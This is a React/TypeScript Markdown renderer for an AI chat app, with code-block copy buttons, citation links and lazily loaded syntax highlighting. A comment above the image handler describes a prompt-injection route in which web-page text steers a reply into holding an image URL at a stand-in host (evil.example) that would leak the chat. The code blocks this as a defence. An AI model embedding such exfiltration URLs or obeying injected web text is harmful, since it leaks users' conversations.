import {
  Children,
  isValidElement,
  memo,
  useEffect,
  useMemo,
  useState,
  type ReactNode,
} from 'react';
import { Check, Copy } from 'lucide-react';
import ReactMarkdown, { type Components } from 'react-markdown';
import remarkGfm from 'remark-gfm';

interface MarkdownRendererProps {
  content: string;
  /** Web pages the reply is based on. Citations like [1] or [1, 2] become small links to them. */
  sources?: { title: string; url: string }[];
  /** Off while a reply is still typing out: highlighting code on every step was slow. */
  highlight?: boolean;
}

interface CodeBlockProps {
  code: string;
  language?: string;
  children: ReactNode;
}

interface CodeElementProps {
  className?: string;
  children?: ReactNode;
}

function getTextContent(node: ReactNode): string {
  if (typeof node === 'string' || typeof node === 'number') {
    return String(node);
  }

  if (Array.isArray(node)) {
    return node.map(getTextContent).join('');
  }

  if (isValidElement<{ children?: ReactNode }>(node)) {
    return getTextContent(node.props.children);
  }

  return '';
}

function CodeBlock({ code, language, children }: CodeBlockProps) {
  const [copied, setCopied] = useState(false);

  const handleCopy = async () => {
    try {
      await navigator.clipboard.writeText(code);
      setCopied(true);
      window.setTimeout(() => setCopied(false), 2000);
    } catch {
      setCopied(false);
    }
  };

  return (
    <div className="code-block">
      <div className="code-block-header">
        <span className="font-mono text-[11.5px] lowercase tracking-wide">{language || 'code'}</span>
        <button type="button" onClick={handleCopy} className="code-copy" aria-label="Copy code">
          {copied ? <Check className="h-3.5 w-3.5" /> : <Copy className="h-3.5 w-3.5" />}
          <span>{copied ? 'Copied' : 'Copy'}</span>
        </button>
      </div>
      <pre className="m-0 overflow-x-auto px-4 py-3.5">
        {/* The block already has its own frame, so the highlighter's own box is switched off. */}
        <code className="hljs !rounded-none !border-0 !bg-transparent !p-0 !shadow-none font-mono text-[13px] leading-relaxed">
          {children}
        </code>
      </pre>
    </div>
  );
}

// Built once. New objects on every render made the formatter redo its setup for each message.
const REMARK_PLUGINS = [remarkGfm];
const NO_PLUGINS: never[] = [];

// Only elements that need behaviour or extra markup are replaced. Spacing and type for headings,
// lists, quotes and inline code live in index.css (.markdown-body), in one place.
const MARKDOWN_COMPONENTS: Components = {
  pre({ children }) {
    const codeNode = Children.toArray(children).find((node) => isValidElement<CodeElementProps>(node));
    if (!isValidElement<CodeElementProps>(codeNode)) {
      return <pre>{children}</pre>;
    }

    const language = /language-([\w+#.-]+)/.exec(codeNode.props.className || '')?.[1];
    const code = getTextContent(codeNode.props.children).replace(/\n$/, '');

    return (
      <CodeBlock code={code} language={language}>
        {codeNode.props.children}
      </CodeBlock>
    );
  },

  // Wide tables scroll sideways inside a rounded frame instead of stretching the page.
  table({ children }) {
    return (
      <div className="table-wrap">
        <table>{children}</table>
      </div>
    );
  },

  a({ children, href }) {
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },

  // Images in a reply are shown as a link, never loaded automatically. A reply can be steered by
  // text from a web page, and an image address like https://evil.example/?q=<your chat> would
  // otherwise send data to that site as soon as the reply appears.
  img({ src, alt }) {
    const url = typeof src === 'string' && /^https:\/\//i.test(src) ? src : null;
    if (!url) return alt ? <span>{alt}</span> : null;
    return (
      <a href={url} target="_blank" rel="noopener noreferrer nofollow" referrerPolicy="no-referrer">
        {alt || 'Image'} (opens in a new tab)
      </a>
    );
  },
};
// ---- Citations ----
// Models cite web results as [1], [2] or [1, 2]. They become small numbered badges that open the
// source; a number with no matching source is removed. Replies without sources are left exactly as
// written (a list like [1, 2, 3] in normal text stays). Code (blocks and `inline`) is never touched.
const CITATION = /\s?\[(\d{1,2}(?:\s*,\s*\d{1,2})*)\](?![(:])/g;
const CITE_PREFIX = '#cite-';

function linkCitations(markdown: string, sourceCount: number): string {
  if (sourceCount === 0) return markdown;
  return markdown
    .split(/(```[\s\S]*?(?:```|$)|`[^`\n]*`)/)
    .map((part, index) => {
      if (index % 2 === 1) return part; // inside a code block
      return part.replace(CITATION, (_match, numbers: string) => {
        const valid = numbers
          .split(',')
          .map((n) => Number(n.trim()))
          .filter((n) => n >= 1 && n <= sourceCount);
        return valid.map((n) => ` [${n}](${CITE_PREFIX}${n})`).join('');
      });
    })
    .join('');
}

function citationLink(sources: { title: string; url: string }[]): Components['a'] {
  return function CitationOrLink({ children, href }) {
    if (href?.startsWith(CITE_PREFIX)) {
      const source = sources[Number(href.slice(CITE_PREFIX.length)) - 1];
      if (!source) return null;
      return (
        <a href={source.url} target="_blank" rel="noopener noreferrer nofollow" referrerPolicy="no-referrer" className="citation" title={source.title}>
          {children}
        </a>
      );
    }
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  };
}

export const MarkdownRenderer = memo(function MarkdownRenderer({
  content,
  highlight = true,
  sources,
}: MarkdownRendererProps) {
  const [highlightPlugin, setHighlightPlugin] = useState<
    typeof import('rehype-highlight').default | null
  >(null);

  useEffect(() => {
    if (!content.includes('```') || highlightPlugin) return;

    let isCurrent = true;
    import('rehype-highlight')
      .then(({ default: plugin }) => {
        if (isCurrent) {
          setHighlightPlugin(() => plugin);
        }
      })
      .catch(() => {
        // The highlighter failed to load (for example a network drop). Code stays readable without colors.
      });

    return () => {
      isCurrent = false;
    };
  }, [content, highlightPlugin]);

  const rehypePlugins = useMemo(
    () => (highlight && highlightPlugin ? [highlightPlugin] : NO_PLUGINS),
    [highlight, highlightPlugin],
  );

  const sourceCount = sources?.length ?? 0;
  const text = useMemo(() => linkCitations(content, sourceCount), [content, sourceCount]);
  const components = useMemo(
    () => (sources?.length ? { ...MARKDOWN_COMPONENTS, a: citationLink(sources) } : MARKDOWN_COMPONENTS),
    [sources],
  );

  return (
    <div className="markdown-body">
      <ReactMarkdown
        remarkPlugins={REMARK_PLUGINS}
        rehypePlugins={rehypePlugins}
        components={components}
      >
        {text}
      </ReactMarkdown>
    </div>
  );
});
